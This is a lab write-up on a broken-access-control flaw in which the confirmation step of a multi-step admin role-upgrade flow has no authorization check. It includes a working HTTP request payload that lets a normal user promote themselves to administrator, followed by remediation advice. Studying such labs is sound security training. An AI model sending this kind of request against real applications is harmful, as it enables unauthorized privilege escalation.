# Multi-step process with no access control on one step

**OWASP 2025 category:** A01 Broken Access Control
**Tools:** Burp Suite (Proxy, Repeater)

## Goal
Promote the normal user "wiener" to administrator by exploiting a missing authorization check on one step of a multi-step admin process.

## Vulnerable endpoint
```
POST /admin-roles
```

## Steps
1. Logged in as admin (`administrator:admin`) to study the role-upgrade flow: selecting a user, then confirming the action on a second step.
2. Captured the confirmation step's request while logged in as admin:
   ```
   POST /admin-roles
   action=upgrade&confirmed=true&username=carlos
   ```
3. Logged in as the normal user (`wiener:peter`) and copied that session's cookie.
4. Took the captured confirmation-step request, replaced the session cookie with wiener's own session, and sent it directly, skipping the first step (user selection) entirely.
5. Changed `username=carlos` to `username=wiener` and sent it.

## Payload
```
POST /admin-roles HTTP/2
Host: <lab-host>
Cookie: session=<wiener's session>
Content-Type: application/x-www-form-urlencoded

action=upgrade&confirmed=true&username=wiener
```

## Result
The request succeeded and wiener's account was promoted to administrator, confirming the lab was solved.

## Why it works
The multi-step process only enforces its admin-only access control check on the first step (selecting a user to promote). The second step, which actually performs the upgrade, trusts that if a request reaches it, the first step's check must already have passed, and performs the action with no further authorization check of its own. By sending the second step's request directly, with a normal user's own session, the entire first-step check is bypassed, and the action executes anyway.

## Impact
Any authenticated user can skip the proper flow and directly invoke privileged actions, as long as they can determine the request format for the unprotected later step. This allowed a normal user to self-promote to administrator with no other technique required.

## Remediation
- Enforce authorization checks independently on every step of a multi-step process, not only the first one.
- Treat the completion of an earlier step as untrusted; do not assume a later step is only reachable after the earlier ones have been correctly completed.
- Where possible, use server-side state (e.g., tracking which step a specific session has legitimately reached) rather than relying on the client to follow the steps in order.

## Takeaways
- Multi-step flows are a common place for access control gaps, since developers often protect the entry point but forget that later steps are independently reachable.
- Always test whether a later step in a sequence can be invoked directly, out of order, and with a different (lower-privileged) session than the one that started the flow.
